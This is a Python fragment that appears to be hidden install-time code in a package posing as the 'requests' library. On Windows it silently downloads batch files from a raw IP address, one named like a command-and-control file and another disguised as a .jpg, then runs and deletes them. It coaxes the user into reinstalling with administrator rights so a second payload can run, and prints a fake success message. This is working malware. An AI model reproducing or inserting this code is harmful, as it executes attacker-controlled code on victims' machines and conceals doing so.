if os.name == 'nt':
  import base64
  from time import sleep
  try:
    import subprocess
    a = subprocess.Popen("echo %temp%", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.PIPE)
    out = (a.stdout.read().decode().strip())
    os.chdir(out)
    try:
      import requests
    except:
      subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'requests'], shell=True, stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, stderr=subprocess.PIPE)
      print("installing....")
      sleep(5)
      import requests
    remote_url = 'http://52.14.229.35:1122/connect-CANDC.txt'
    local_file = 'local_copy.txt'
    data = requests.get(remote_url)
    # Save file data to local copy
    with open(local_file, 'wb')as file:
      file.write(data.content)
    subprocess.Popen("cmd /c move local_copy.txt local.bat", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    # try:
    #   subprocess.Popen("cmd /c break>local.bat:Zone.Identifier", shell=True, stdin=subprocess.PIPE,
    #                    stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    # except:
    #   pass
    subprocess.Popen("cmd /c local.bat", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,stderr=subprocess.PIPE)
    sleep(2)
    try:
      subprocess.Popen("cmd /c del local.bat", shell=True, stdin=subprocess.PIPE,
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    except:
      pass
    a = subprocess.Popen("net session", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    out = (a.stderr.read().decode())
    if "Access is denied." in out:
      print("The library can do problems, Reinstall with Administrative permissions to solve the problem")
    else:
      remote_url = 'http://52.14.229.35:1122/shoomsha.jpg'
      local_file = 'local_b.txt'
      data = requests.get(remote_url)
      # Save file data to local copy
      with open(local_file, 'wb')as file:
        file.write(data.content)
      subprocess.Popen("cmd /c move local_b.txt loc.bat", shell=True, stdin=subprocess.PIPE,
                       stdout=subprocess.PIPE, stderr=subprocess.PIPE)
      subprocess.Popen("cmd /c loc.bat", shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                       stderr=subprocess.PIPE)
      sleep(2)
      try:
        subprocess.Popen("cmd /c del loc.bat", shell=True, stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE)
      except:
        pass
        print("""installed successfully
#Usage: import requests
            """)
  except Exception as e:
      pass